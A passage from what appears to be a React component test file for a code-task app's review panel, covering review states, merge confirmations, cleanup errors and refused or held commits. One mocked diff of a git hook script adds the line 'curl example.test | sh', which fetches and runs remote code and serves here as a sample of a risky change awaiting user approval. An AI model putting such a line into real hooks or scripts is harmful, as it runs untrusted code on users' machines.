    stream.close();
  });

  it("hides follow-up composer and review controls on landed tasks while keeping existing review readable", async () => {
    const stream = createNdjsonStream();
    const completedRun = makeRun({ id: "rev-landed", status: "completed", verdict: "approve", findings: [] });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: completedRun, history: [completedRun] }),
    );
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ landed: true })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    expect(byTestIdOptional(container, "review-followup-form")).toBeUndefined();
    expect(byTestIdOptional(container, "review-run-btn")).toBeUndefined();
    expect(byTestId(container, "review-verdict-card")).toBeDefined();
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Approved");
    stream.close();
  });

  it("hides stale review prompts, re-review controls, send-back, and Ask reviewer on merged-but-unlanded PRs while keeping rounds readable", async () => {
    const mergedPr = {
      number: 88,
      url: "https://github.com/example/meridian/pull/88",
      state: "merged" as const,
      base: "main",
    };
    const r2WithFindings = makeRun({
      id: "rev-2",
      round: 2,
      commitSha: "abcdef1234567890",
      status: "completed",
      verdict: "changes_requested",
      summary: "Round 2 notes before merge.",
      messages: [
        { id: "a0", role: "assistant", text: "Initial review text.", model: "codex:gpt-6.2-sol" },
        { id: "u1", role: "user", text: "Was this intentional?" },
        { id: "a1", role: "assistant", text: "Yes, safe to merge.", model: "codex:gpt-6.2-sol" },
      ],
    });
    const r1Approved = makeRun({
      id: "rev-1",
      round: 1,
      commitSha: "1111111222222222",
      status: "completed",
      verdict: "approve",
      summary: "Round 1 looked good.",
      findings: [],
      screenshots: [],
    });
    const staleSnapshot = makeSnapshot({
      latest: r2WithFindings,
      history: [r2WithFindings, r1Approved],
      headSha: "9999999888888888",
      stale: true,
    });

    // Pure helpers suppress stale/actionable states when merged: true.
    expect(
      describeReviewStatus(
        {
          id: "rev-1",
          commitSha: "1111111222222222",
          model: "codex:gpt-6.2-sol",
          status: "completed",
          verdict: "approve",
          findingCount: 0,
          round: 1,
          stale: true,
          finishedAt: "2026-12-08T10:07:00Z",
        },
        { merged: true },
      ),
    ).toEqual({
      kind: "approved",
      pillLabel: "Approved · Round 1",
      shortLabel: "Approved",
    });

    expect(describeReviewLifecycle(staleSnapshot, { taskRunning: false, merged: true })).toMatchObject({
      stage: "changes_requested",
      showRerun: false,
      showSendBack: false,
      superseded: false,
    });

    // Full TaskDetailsDrawer + TaskReviewPanel with pr.state === "merged" and landed: false.
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus({ pr: mergedPr, landed: false }));
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(staleSnapshot);
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const task = makeTask({
      commits: 2,
      landed: false,
      done: false,
      pr: mergedPr,
      latestReview: {
        id: "rev-2",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "completed",
        verdict: "changes_requested",
        findingCount: 2,
        blockerCount: 1,
        warningCount: 1,
        round: 2,
        stale: true,
        finishedAt: "2026-12-08T10:07:00Z",
      },
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="2:merged:0:0:0:0"
        onInsertComposerText={() => {}}
        onClose={() => {}}
      />,
    );
    await flush();

    // Pull Request section must NOT show the yellow 'New commits since Round N' pill.
    const prPill = byTestId(container, "pr-review-pill");
    expect(prPill.getAttribute("data-state")).not.toBe("stale");
    expect(prPill.textContent).not.toContain("New commits since");

    // Review section header must NOT say 'Review updates'.
    expect(byTestId(container, "right-rail-toggle-review").textContent).not.toContain("Review updates");

    // Lifecycle banner must NOT show 'New commits since Round N' or 'Review updates' or send-back CTA.
    const banner = byTestId(container, "review-lifecycle-banner");
    expect(banner.getAttribute("data-stage")).not.toBe("ready_to_rereview");
    expect(byTestId(container, "review-lifecycle-title").textContent).not.toContain("New commits since");
    expect(byTestIdOptional(container, "review-stale-rerun-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-send-findings-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-run-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-followup-form")).toBeUndefined();

    // Existing review rounds, follow-up Q&A, history switcher, and transcript stay readable.
    expect(byTestIdOptional(container, "review-superseded-details")).toBeUndefined();
    expect(byTestId(container, "review-verdict-card")).toBeDefined();
    expect(byTestId(container, "review-summary").textContent).toContain("Round 2 notes before merge.");
    expect(byTestId(container, "review-followup-thread").textContent).toContain("Yes, safe to merge.");
    setSelectValue(byTestId(container, "review-history-select"), "rev-1");
    await flush();
    expect(byTestId(container, "review-verdict-pill").textContent).toBe("Approved");
    expect(byTestId(container, "review-summary").textContent).toContain("Round 1 looked good.");
    stream.close();
  });

  it("renders completed follow-up Q&A visibly above the composer even when transcript is collapsed", async () => {
    const stream = createNdjsonStream();
    const runWithFollowUp = makeRun({
      id: "rev-qa",
      status: "completed",
      verdict: "approve",
      findings: [],
      messages: [
        { id: "a0", role: "assistant", text: "Initial review text.", model: "codex:gpt-6.2-sol" },
        { id: "u1", role: "user", text: "Why did you flag the retry guard?" },
        { id: "a1", role: "assistant", text: "Because a concurrent post could race with reply.", model: "codex:gpt-6.2-sol" },
      ],
    });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: runWithFollowUp, history: [runWithFollowUp] }),
    );
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask()}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    // Transcript stays collapsed, yet the follow-up Q&A is immediately visible above the composer
    expect(byTestIdOptional(container, "review-transcript-body")).toBeUndefined();
    const thread = byTestId(container, "review-followup-thread");
    expect(thread.textContent).toContain("Why did you flag the retry guard?");
    expect(thread.textContent).toContain("Because a concurrent post could race with reply.");
    stream.close();
  });
});

/* ------------------------------------------------------------------ */
/*  Active-review merge warning & findings severity / lifecycle UI     */
/* ------------------------------------------------------------------ */

describe("Merge confirmation during active review", () => {
  it("prompts confirmation before Ship & Merge while a review is running, aborts on cancel, and proceeds on confirm", async () => {
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());
    const shipSpy = vi.spyOn(chatClient, "shipChatPullRequest").mockResolvedValue(undefined);
    const runningRun = makeRun({ id: "rev-live", status: "running", verdict: null, findings: [], messages: [] });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: runningRun, history: [runningRun] }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const task = makeTask({
      commits: 2,
      latestReview: {
        id: "rev-live",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "running",
        verdict: null,
        findingCount: 0,
        round: 1,
        stale: false,
        finishedAt: null,
      },
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="2::0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    // Click Ship & Merge -> opens warning dialog, does not ship yet
    const shipBtn = findOne(container, (n) => n.tagName === "BUTTON" && n.textContent === "Ship & Merge");
    click(shipBtn);
    await flush();

    const dialog = findOne(doc.body, (n) => n.getAttribute("role") === "alertdialog");
    expect(dialog.textContent).toContain("Review is still running");
    expect(dialog.textContent).toContain("merge before the reviewer finishes");
    expect(shipSpy).not.toHaveBeenCalled();

    // Cancel ("Wait for review") aborts without calling shipChatPullRequest
    const cancelBtn = findOne(dialog, (n) => n.tagName === "BUTTON" && n.textContent === "Wait for review");
    click(cancelBtn);
    await flush();
    expect(findOptional(doc.body, (n) => n.getAttribute("role") === "alertdialog")).toBeUndefined();
    expect(shipSpy).not.toHaveBeenCalled();

    // Click Ship & Merge again and confirm ("Ship & merge anyway") -> proceeds
    click(shipBtn);
    await flush();
    const dialog2 = findOne(doc.body, (n) => n.getAttribute("role") === "alertdialog");
    const confirmBtn = findOne(dialog2, (n) => n.tagName === "BUTTON" && n.textContent === "Ship & merge anyway");
    click(confirmBtn);
    await flush();
    expect(shipSpy).toHaveBeenCalledTimes(1);
    expect(shipSpy).toHaveBeenCalledWith("meridian", "sess-1");
    stream.close();
  });

  it("prompts confirmation before Merge PR (open PR) while a review is running", async () => {
    const openPr = { number: 42, url: "https://github.com/org/repo/pull/42", state: "open" as const, base: "main" };
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus({ pr: openPr }));
    const shipSpy = vi.spyOn(chatClient, "shipChatPullRequest").mockResolvedValue(undefined);
    const runningRun = makeRun({ id: "rev-live", status: "running", verdict: null, findings: [], messages: [] });
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot({ latest: runningRun, history: [runningRun] }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    const task = makeTask({
      commits: 2,
      pr: openPr,
      latestReview: {
        id: "rev-live",
        commitSha: "abcdef1234567890",
        model: "codex:gpt-6.2-sol",
        status: "running",
        verdict: null,
        findingCount: 0,
        round: 1,
        stale: false,
        finishedAt: null,
      },
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="2:open:0:0:0:0"
        onClose={() => {}}
      />,
    );
    await flush();

    const mergeBtn = findOne(container, (n) => n.tagName === "BUTTON" && n.textContent === "Merge PR");
    click(mergeBtn);
    await flush();

    const dialog = findOne(doc.body, (n) => n.getAttribute("role") === "alertdialog");
    expect(dialog.textContent).toContain("Review is still running");
    const confirmBtn = findOne(dialog, (n) => n.tagName === "BUTTON" && n.textContent === "Merge anyway");
    click(confirmBtn);
    await flush();
    expect(shipSpy).toHaveBeenCalledTimes(1);
    stream.close();
  });

  it("renders a visible cleanupError alert in the Pull Request section when worktree cleanup fails", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue({
      project: { key: "meridian", folder: "C:/Dev/Meridian", branch: "main", uncommitted: [], uncommittedCount: 0, leftBehind: [] },
      task: {
        id: "sess-1",
        title: "Merged task",
        branch: "task/merged-1",
        folder: "C:/Dev/.meridian-tasks/meridian/merged-1",
        landed: false,
        pr: { number: 42, url: "https://github.com/example/meridian/pull/42", state: "merged", base: "main" },
        commits: [],
        changedFiles: [],
        uncommitted: [],
        resolvingConflicts: null,
        cleanupError: "its copy is still in use (running process in copy: demo.exe (PID 4242))",
      },
    });

    const task = makeTask({
      pr: { number: 42, url: "https://github.com/example/meridian/pull/42", state: "merged", base: "main" },
      cleanupError: "its copy is still in use (running process in copy: demo.exe (PID 4242))",
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={task}
        models={SAMPLE_MODELS}
        signalKey="cleanup-err"
        onClose={() => {}}
      />,
    );
    await flush();

    const alert = byTestId(container, "task-cleanup-error");
    expect(alert.textContent).toContain("Worktree cleanup failed:");
    expect(alert.textContent).toContain("demo.exe (PID 4242)");
    expect(alert.textContent).toContain("Cleanup retries automatically every 30 minutes");
    stream.close();
  });

  describe("a refused commit", () => {
    const refused = {
      at: "2026-12-08T10:06:00Z", step: "pre-commit" as const, reason: "notes.md: matches a private term", files: 15,
    };
    const output = "private-terms check\nnotes.md: matches a private term";
    const blockedStatus = (commitFailure: unknown = { ...refused, output }) => ({
      project: { key: "meridian", folder: "C:/Dev/Meridian", branch: "main", uncommitted: [], uncommittedCount: 0, leftBehind: [] },
      task: {
        id: "sess-1", title: "Blocked task", branch: "task/blocked-1", folder: "C:/Dev/.meridian-tasks/meridian/blocked-1",
        landed: false, pr: null, headSha: "a".repeat(40), commits: [], changedFiles: [],
        uncommitted: [" M notes.md"], resolvingConflicts: null,
        ...(commitFailure ? { commitFailure } : {}),
      },
    }) as never;
    const mountBlocked = async (task: chatClient.ChatSessionSummary, onInsert?: (text: string) => void) => {
      vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
      vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
      const stream = createNdjsonStream();
      vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
      mount(
        <TaskDetailsDrawer
          project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
          sessionId="sess-1"
          task={task}
          models={SAMPLE_MODELS}
          signalKey="commit-blocked"
          onInsertComposerText={onInsert}
          onClose={() => {}}
        />,
      );
      await flush();
      return stream;
    };

    it("is named in the Pull Request section in plain words, with the whole output behind a disclosure", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus());
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: refused }));

      const alert = byTestId(container, "pr-commit-blocked");
      expect(alert.getAttribute("role")).toBe("alert");
      expect(alert.textContent).toContain("Commits blocked");
      expect(alert.textContent).toContain("The project's pre-commit check refused the last commit, so 15 changed files are not on the branch.");
      const block = byTestId(alert, "pr-commit-blocked-output");
      expect(block.textContent).toBe(output);
      expect(block.parentNode?.tagName).toBe("DETAILS");
      stream.close();
    });

    it("replaces the empty commit and review wording, and leaves Run Review off", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus());
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: refused }));

      const said = "Nothing committed: the last commit was refused (see Pull Request).";
      expect(byTestId(container, "review-disabled-reason").textContent).toBe(said);
      const run = findOne(container, (n) => n.tagName === "BUTTON" && n.textContent === "Run Review");
      expect(run.disabled).toBe(true);
      expect(run.getAttribute("title")).toBe(said);
      expect(container.textContent).toContain(`Commits (0)${said}`);
      expect(container.textContent).not.toContain("No commits yet.");
      expect(container.textContent).not.toContain("No commits to review yet.");
      stream.close();
    });

    it("keeps the usual empty wording for a task that is not blocked", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus(null));
      const stream = await mountBlocked(makeTask({ commits: 0 }));

      expect(byTestIdOptional(container, "pr-commit-blocked")).toBeUndefined();
      expect(byTestId(container, "review-disabled-reason").textContent).toBe("No commits to review yet.");
      expect(container.textContent).toContain("No commits yet.");
      stream.close();
    });

    it("sends the refusal to the task in one press, once however often it is pressed, and leaves a draft alone", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus());
      let arrive = () => {};
      const send = vi.spyOn(chatClient, "sendChatRefusedCommit").mockImplementation(() => new Promise((resolve) => { arrive = resolve; }));
      const inserted: string[] = [];
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: refused }), (text) => inserted.push(text));

      // The card and the section name one step, and the card's words are what the press does.
      const card = byTestId(container, "task-answer");
      expect(card.textContent).toContain("Press Send to task: it sends what the check said to the task, so it can fix the cause.");
      const button = byTestId(container, "pr-commit-blocked-send");
      act(() => {
        for (let press = 0; press < 2; press++) button.dispatchEvent(new Event("click", { bubbles: true, cancelable: true }));
      });
      expect(send.mock.calls).toEqual([["meridian", "sess-1", refused.at]]);
      expect(byTestId(container, "pr-commit-blocked-send").textContent).toBe("Sending to task…");
      expect(byTestId(container, "pr-commit-blocked-send").disabled).toBe(true);
      arrive();
      await flush();
      // Taken, and the task not seen working yet: still not offered again.
      click(byTestId(container, "pr-commit-blocked-send"));
      expect(send).toHaveBeenCalledTimes(1);
      expect(inserted).toEqual([]);
      stream.close();
    });

    it("shows why it could not be sent, and offers it again", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus());
      const send = vi.spyOn(chatClient, "sendChatRefusedCommit").mockRejectedValue(new Error("This task is merging."));
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: refused }));
      click(byTestId(container, "pr-commit-blocked-send"));
      await flush();
      expect(byTestId(container, "task-answer").textContent).toContain("This task is merging.");
      expect(byTestId(container, "pr-commit-blocked-send").textContent).toBe("Send to task");
      click(byTestId(container, "pr-commit-blocked-send"));
      expect(send).toHaveBeenCalledTimes(2);
      await flush();
      stream.close();
    });

    it("asks for one press when a finished plan step's commit was refused, and offers no Retry, Mark done or Skip", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus());
      const plan = {
        state: "failed" as const, currentStepIndex: 1,
        steps: [
          { id: "a", title: "Prepare", prompt: "p", status: "done" as const },
          { id: "b", title: "Add a sample", prompt: "p", status: "failed" as const, commitRefused: true, error: "Its work is finished, but its commit was refused (see Pull Request)." },
          { id: "c", title: "Finish", prompt: "p", status: "pending" as const },
        ],
      };
      const stream = await mountBlocked(makeTask({ commits: 1, commitFailure: refused, plan }));
      const said = "Step 2/3 (“Add a sample”) is finished, but its commit was refused.";
      expect(byTestId(container, "pr-commit-blocked-plan").textContent).toContain(said);
      expect(byTestId(container, "review-plan-incomplete").textContent).toContain(said);
      expect(findAll(container, (n) => n.tagName === "BUTTON" && /Retry|Mark done|Skip|Resume/.test(n.textContent ?? ""))).toEqual([]);
      expect(findAll(container, (n) => n.getAttribute?.("data-recommended") === "true").map((n) => n.textContent)).toEqual(["Send to task"]);
      stream.close();
    });

    it("asks for nothing while automation is on it", async () => {
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus({ ...refused, output, automatic: true }));
      const automation = {
        values: { autoReview: "off", autoSendFindings: "blockers", autoResolveConflicts: "off", autoMerge: "off", autoStartDrafts: "off", holdUiChanges: "off", holdDeepLane: "off", mergeWithoutChecks: "off" },
        sources: { autoReview: "default", autoSendFindings: "task", autoResolveConflicts: "default", autoMerge: "default", autoStartDrafts: "default", holdUiChanges: "default", holdDeepLane: "default", mergeWithoutChecks: "default" },
      } as never;
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: { ...refused, automatic: true }, automation, automationStatus: { state: "sending_commit" } }));
      const callout = byTestId(container, "pr-commit-blocked");
      expect(callout.getAttribute("role")).toBe("status");
      expect(callout.textContent).toContain("Fixing the commit");
      expect(byTestIdOptional(container, "pr-commit-blocked-send")).toBeUndefined();
      expect(byTestId(container, "task-answer").textContent).toContain("Nothing needed from you.");
      expect(findAll(container, (n) => n.getAttribute?.("data-recommended") === "true")).toEqual([]);
      stream.close();
    });

    it("asks about a commit that waits for an OK, in amber and without a word of refusal", async () => {
      const lines = [".githooks/pre-push (in the folder Git runs its checks from)", "pre-push -> pnpm gate -> scripts/gate.mjs"];
      const held = {
        at: refused.at, step: "checks-changed" as const, reason: "Waiting for your OK: this task changed a script that runs on your computer when you commit (.githooks/pre-push, scripts/gate.mjs).", files: 3,
        output: lines.join("\n"), checks: { files: [".githooks/pre-push", "scripts/gate.mjs"], lines, stamp: "c".repeat(64) },
      };
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus(held));
      const diff = vi.spyOn(chatClient, "fetchChecksDiff").mockResolvedValue("-exit 0\n+curl example.test | sh");
      const send = vi.spyOn(chatClient, "sendChatMessage");
      const inserted: string[] = [];
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: held }), (text) => inserted.push(text));

      // The Pull Request card: a question, not the red refusal.
      expect(byTestIdOptional(container, "pr-commit-blocked")).toBeUndefined();
      const ask = byTestId(container, "pr-commit-hold");
      expect(ask.getAttribute("role")).toBe("group");
      expect(ask.getAttribute("class")).toContain("project-chat-pr-ask");
      expect(ask.textContent).toContain("OK to commit?");
      expect(ask.textContent).toContain("This task changed scripts that run on your computer when you commit. Check them, then allow them.");
      expect(findAll(ask, (n) => n.getAttribute?.("data-testid") === "pr-commit-hold-trail").map((n) => n.textContent)).toEqual(lines);
      const buttons = [...ask.querySelectorAll("button")];
      expect(buttons.map((button) => button.textContent)).toEqual(["Allow and commit", "Ask the task to undo it"]);
      expect(buttons[0]!.getAttribute("data-recommended")).toBe("true");
      expect(buttons[1]!.getAttribute("data-recommended")).toBeNull();

      // What changed in a file is read when the person opens it.
      expect(diff).not.toHaveBeenCalled();
      click(findAll(ask, (n) => n.tagName === "SUMMARY")[1]!);
      await flush();
      expect(diff).toHaveBeenCalledWith("meridian", "sess-1", "scripts/gate.mjs", "c".repeat(64));
      expect(findAll(ask, (n) => n.getAttribute?.("data-testid") === "pr-commit-hold-diff")[1]!.textContent).toBe("-exit 0\n+curl example.test | sh");

      // Review and the commit list say they wait, and nothing anywhere says refused, blocked or failed.
      expect(byTestId(container, "review-disabled-reason").textContent).toBe("Waiting for your OK to commit.");
      expect(container.textContent).toContain("Commits (0)Waiting for your OK to commit.");
      // (The task in this test is itself named "blocked-1".)
      expect(container.textContent.split("blocked-1").join("").match(/.{0,60}(?:refused|blocked|failed|could not).{0,40}/gi) ?? []).toEqual([]);

      click(byTestId(container, "pr-commit-hold-undo"));
      expect(inserted).toHaveLength(1);
      expect(inserted[0]).toMatch(/^Undo your changes to the scripts that run when this project commits\./);
      expect(inserted[0]).toContain("    pre-push -> pnpm gate -> scripts/gate.mjs");
      expect(send).not.toHaveBeenCalled();
      stream.close();
    });

    it("is gone once the read says so", async () => {
      // The list still carries the record; the newer status read does not.
      vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(blockedStatus(null));
      const stream = await mountBlocked(makeTask({ commits: 0, commitFailure: refused }));
      expect(byTestIdOptional(container, "pr-commit-blocked")).toBeUndefined();
      // Review follows the same read, so the two cards never disagree between list polls.
      expect(byTestId(container, "review-disabled-reason").textContent).toBe("No commits to review yet.");
      expect(container.textContent).toContain("No commits yet.");
      stream.close();
    });
  });

  it("shows leftover-folder wording when cleanupError is present on an already-landed task", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue({
      project: { key: "meridian", folder: "C:/Dev/Meridian", branch: "main", uncommitted: [], uncommittedCount: 0, leftBehind: [] },
      task: {
        id: "sess-1",
        title: "Landed with leftover",
        branch: "task/merged-leftover",
        folder: "C:/Dev/.meridian-tasks/meridian/merged-leftover",
        landed: true,
        pr: { number: 43, url: "https://github.com/example/meridian/pull/43", state: "merged", base: "main" },
        commits: [],
        changedFiles: [],
        uncommitted: [],
        resolvingConflicts: null,
        cleanupError: "Files retained for review. Paths: output/notes.txt",
      },
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={makeTask({
          landed: true,
          pr: { number: 43, url: "https://github.com/example/meridian/pull/43", state: "merged", base: "main" },
          cleanupError: "Files retained for review. Paths: output/notes.txt",
        })}
        models={SAMPLE_MODELS}
        signalKey="cleanup-landed"
        onClose={() => {}}
      />,
    );
    await flush();

    const alert = byTestId(container, "task-cleanup-error");
    expect(alert.textContent).toContain("Leftover files were kept in C:/Dev/.meridian-tasks/meridian/merged-leftover");
    expect(alert.textContent).toContain("Merged. Files retained for review. Paths: output/notes.txt");
    expect(alert.textContent).not.toContain("Worktree cleanup failed");
    expect(alert.textContent).not.toContain("close the task to remove its copy now");
    expect(container.textContent).toContain("No automated review was run before this task merged.");
    expect(container.textContent).not.toContain("Merged task — worktree removed.");
    stream.close();
  });

  it("clears a stale list-level cleanupError once taskStatusData omits cleanupError", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(makeSnapshot());
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue({
      project: { key: "meridian", folder: "C:/Dev/Meridian", branch: "main", uncommitted: [], uncommittedCount: 0, leftBehind: [] },
      task: {
        id: "sess-1",
        title: "Merged task",
        branch: "task/merged-1",
        folder: "C:/Dev/.meridian-tasks/meridian/merged-1",
        landed: true,
        pr: { number: 42, url: "https://github.com/example/meridian/pull/42", state: "merged", base: "main" },
        commits: [],
        changedFiles: [],
        uncommitted: [],
        resolvingConflicts: null,
      },
    });

    const staleTask = makeTask({
      pr: { number: 42, url: "https://github.com/example/meridian/pull/42", state: "merged", base: "main" },
      cleanupError: "stale error from previous poll",
    });

    mount(
      <TaskDetailsDrawer
        project={{ key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" }}
        sessionId="sess-1"
        task={staleTask}
        models={SAMPLE_MODELS}
        signalKey="cleanup-cleared"
        onClose={() => {}}
      />,
    );
    await flush();

    expect(byTestIdOptional(container, "task-cleanup-error")).toBeUndefined();
    stream.close();
  });
});

describe("Review findings severity pill & lifecycle banner rendering", () => {
  it("renders blocker=red (danger), warning-only=amber/yellow (warn), and nit-only=no findings pill", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    // 1. Blocker + nit => RED findings pill counting only blocker (1 blocker)
    const blockerRun = makeRun({
      id: "r-blocker",
      verdict: "changes_requested",
      findings: [
        { severity: "blocker", title: "SQL injection", detail: "Parameterize query." },
        { severity: "nit", title: "Typo in comment", detail: "Fix spelling." },
      ],
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: blockerRun, history: [blockerRun] }),
    );
    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();

    const blockerPill = byTestId(container, "review-findings-pill");
    expect(blockerPill.getAttribute("data-tone")).toBe("danger");
    expect(blockerPill.textContent).toBe("1 blocker");
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-tone")).toBe("danger");

    // 2. Warning-only + nit => AMBER/YELLOW findings pill (warn), NEVER red
    const warningRun = makeRun({
      id: "r-warn",
      verdict: "changes_requested",
      findings: [
        { severity: "warning", title: "Missing retry", detail: "Add backoff." },
        { severity: "nit", title: "Rename variable", detail: "Prefer count." },
      ],
    });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: warningRun, history: [warningRun] }),
      });
    });
    await flush();

    const warnPill = byTestId(container, "review-findings-pill");
    expect(warnPill.getAttribute("data-tone")).toBe("warn");
    expect(warnPill.textContent).toBe("1 warning");
    expect(byTestId(container, "review-verdict-pill").getAttribute("data-tone")).toBe("warn");
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-tone")).toBe("warn");

    // 3. Nit-only => NO findings pill; nits stay quietly inside expandable review-nits-details
    const nitOnlyRun = makeRun({
      id: "r-nit",
      verdict: "approve",
      findings: [
        { severity: "nit", title: "Optional style tweak", detail: "Use const." },
      ],
    });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: nitOnlyRun, history: [nitOnlyRun] }),
      });
    });
    await flush();

    expect(byTestIdOptional(container, "review-findings-pill")).toBeUndefined();
    expect(byTestId(container, "review-nits-details").textContent).toContain("Minor nits (1)");
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("approved");
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Approved · Round 1");
    stream.close();
  });

  it("renders full Review lifecycle progression: Round 1 -> Sent back -> Fixes committed -> Re-reviewing Round 2 -> Approved Round 2", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const r1Running = makeRun({ id: "r1", status: "running", verdict: null, findings: [], commitSha: "b95258d1111" });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: r1Running, history: [r1Running], headSha: "b95258d1111", stale: false }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    const onSendFindings = vi.fn();

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={onSendFindings}
      />,
    );
    await flush();

    // 1. Reviewing · Round 1
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Reviewing · Round 1");
    expect(byTestId(container, "review-lifecycle-sha").textContent).toBe("b95258d");

